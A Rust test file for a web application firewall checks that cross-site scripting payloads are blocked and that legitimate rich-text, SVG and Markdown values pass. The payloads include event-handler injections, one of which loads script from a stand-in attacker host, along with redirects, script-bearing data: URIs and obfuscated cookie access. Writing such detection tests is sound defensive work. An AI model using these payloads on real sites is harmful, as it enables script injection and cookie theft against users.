//! Cross-site scripting read from the markup's structure and from script syntax, each
//! beside the legitimate values it must let through: rich-text bodies (images, embeds,
//! SVG icons, e-mail templates), Markdown and code in prose. The legitimate values are
//! made up in the shape of real traffic; none is copied from a data set.

use pattern_guard_waf::Inspector;

const BLOCK: f64 = 7.0;

fn score(w: &Inspector, location: &str, v: &str) -> f64 {
    w.inspect_value(location, v, false).map_or(0.0, |f| f.score)
}

fn blocks(w: &Inspector, location: &str, v: &str) {
    let s = score(w, location, v);
    assert!(s >= BLOCK, "{location} {v:?} scored {s}");
}

fn passes(w: &Inspector, location: &str, v: &str) {
    let s = score(w, location, v);
    assert!(s < BLOCK, "{location} {v:?} scored {s}");
}

/// An event handler where the tokenizer finds one: glued to a quoted value, after a `>`
/// inside a quoted value, with a namespace prefix.
#[test]
fn event_handlers_as_the_tokenizer_reads_them() {
    let w = Inspector::new();
    for loc in ["query:q", "json.body"] {
        for attack in [
            "<x 1='1'onxxx=1",
            "<x 1=\">\" onxxx=1",
            "<p title=\">\"onmouseover=alert(1)>x</p>",
            "<x a=\">\" b onpointerrawupdate=import('//evil.example/x.js')>",
            "<x:template xmlns:x=\"http://www.wapforum.org/2001/wml\" x:ontimer=\"alert(1)\">",
        ] {
            blocks(&w, loc, attack);
        }
    }
    for legit in [
        "<a href=/help data-online=yes aria-label=\"Online help\">Help</a>",
        "<div class=toggle data-on-click=menu v-on:click=open>Menu</div>",
    ] {
        passes(&w, "json.body", legit);
    }
}

/// `<base href>` moves the page's relative URLs (scripts too) to another host; a meta
/// refresh with a URL navigates. A template's `<base target>`, its content type and an
/// automatic reload are neither.
#[test]
fn base_href_and_meta_refresh() {
    let w = Inspector::new();
    for (loc, attack) in [
        ("query:q", "<base href=//evil.example/>"),
        ("query:q", "<BASE dsfds HREF / ="),
        (
            "json.body",
            "<p>hi</p><base href=\"https://evil.example/\">",
        ),
        (
            "query:q",
            "<meta http-equiv=\"refresh\" content=\"0;url=https://evil.example/\">",
        ),
        (
            "body:payload",
            "<meta http-equiv=\"refresh\" content=\"0; http://evil.example/?</a>",
        ),
        ("body:var", "<meta http-equiv=\"refresh\""),
    ] {
        blocks(&w, loc, attack);
    }
    for legit in [
        "<base target=_blank><p>Links open in a new tab.</p>",
        "<meta http-equiv=Content-Type content=\"text/html; charset=utf-8\">",
        "<meta http-equiv=refresh content=600><p>Live scores</p>",
    ] {
        passes(&w, "json.template", legit);
    }
}

/// A frame, embed or object that shows an HTML, SVG or XML document from a `data:` URI
/// runs its script. Images, SVG ones included, and PDF previews run none.
#[test]
fn data_documents_in_frames() {
    let w = Inspector::new();
    for (loc, attack) in [
        (
            "json.body",
            "<embed src=\"data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+\">",
        ),
        (
            "query:q",
            "<object data=data:application/xhtml+xml;base64,PHgvPg== width=9>",
        ),
        ("json.body", "<iframe src=' data:text/xml,<x/>'>"),
    ] {
        blocks(&w, loc, attack);
    }
    for legit in [
        "<img src=\"data:image/svg+xml;base64,PHN2Zz48cGF0aCBkPSJtMCAwIi8+PC9zdmc+\" alt=\"chart\">",
        "<embed src=\"data:application/pdf;base64,JVBERi0xLjQKJcOkw7zDtsOf\" type=\"application/pdf\">",
        "<iframe src=\"https://www.youtube.com/embed/abc\" allowfullscreen></iframe>",
    ] {
        passes(&w, "json.body", legit);
    }
}

/// The document in a base64 `data:` URI of an HTML or script type is read: what a frame
/// or link would show. Images in rich text, SVG ones included, are pictures.
#[test]
fn base64_data_documents_are_read() {
    let w = Inspector::new();
    for (loc, attack) in [
        (
            "query:q",
            "data:text/html;base64,PHN2Zy9vbmxvYWQ9YWxlcnQoMik+",
        ),
        (
            "json.link",
            "data:text/html;charset=utf-8;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==",
        ),
        (
            "json.href",
            "<a href='data:application/xhtml+xml;base64,PHggb25tb3VzZW92ZXI9YWxlcnQoMSk+'>x</a>",
        ),
    ] {
        blocks(&w, loc, attack);
    }
    // an SVG with an embedded raster image, as drawing programs export it
    let svg = "PHN2ZyB4bWxucz0iaHR0cDovL3d3dy53My5vcmcvMjAwMC9zdmciPjxpbWFnZSB4bGluazpocmVmPSJkYXRhOmltYWdlL3BuZztiYXNlNjQsaVZCT1IiLz48L3N2Zz4=";
    for legit in [
        format!("<img src=\"data:image/svg+xml;base64,{svg}\" alt=\"chart\">"),
        "<img src=\"data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg==\">".to_string(),
    ] {
        passes(&w, "json.body", &legit);
    }
}

/// An SVG animation that writes script into an event handler attribute; animations of
/// presentation attributes are drawings.
#[test]
fn svg_animation_of_an_event_handler() {
    let w = Inspector::new();
    for attack in [
        "<set attributeName=\"onmouseover\" to=\"alert(1)\"/>",
        "<animate attributeName=\"onunload\" to=\"alert(1)\"/>",
        "<animate to=alert(1) attributename=onbegin dur=1s>",
    ] {
        blocks(&w, "query:q", attack);
        blocks(&w, "json.body", attack);
    }
    for legit in [
        "<animate attributeName=\"opacity\" from=\"0\" to=\"1\" dur=\"1s\" repeatCount=indefinite />",
        "<set attributeName=\"fill\" to=\"red\" begin=click>",
    ] {
        passes(&w, "json.body", legit);
    }
}

/// A global reached through parentheses (`(document)["cookie"]`) or called by a name the
/// payload computes (`top[…](1)`); Markdown links and prose with brackets are neither.
#[test]
fn globals_through_parentheses_and_computed_names() {
    let w = Inspector::new();
    for attack in [
        "(document)[\"cookie\"]",
        "(document/*foo*/)[\"cookie\"]",
        "top[8680439..toString(30)](1)",
        "self[atob('YWxlcnQ=')](1)",
        "(window)[`al`+`ert`](1)",
    ] {
        blocks(&w, "json.q", attack);
    }
    for legit in [
        "Back to top[1](#top), and see the parent[2](notes) section",
        "Set the window [width] (in pixels) and the top [margin] (in points)",
        "| top[0] | self[1] |",
    ] {
        passes(&w, "json.body", legit);
    }
}

/// A value that ends the page's script statement or block, calls, and comments out the
/// rest of the line: the shape of scanners' script-context probes. Code in prose opens
/// what it closes.
#[test]
fn script_statement_breakout() {
    let w = Inspector::new();
    for attack in [
        "48e71;alert(1)//503466e3",
        "a29b1;alert(888)//a62b7156d82",
        "}alert(/x/);{//",
        "1;confirm(1)<!--",
    ] {
        blocks(&w, "json.q", attack);
    }
    for legit in [
        "function save(){ store(); } alert(\"saved\"); // done",
        "if (ok) { next(); }; alert(msg); // show it",
        "Step 3; alert (the on-call team) // see the runbook",
    ] {
        passes(&w, "json.body", legit);
    }
}
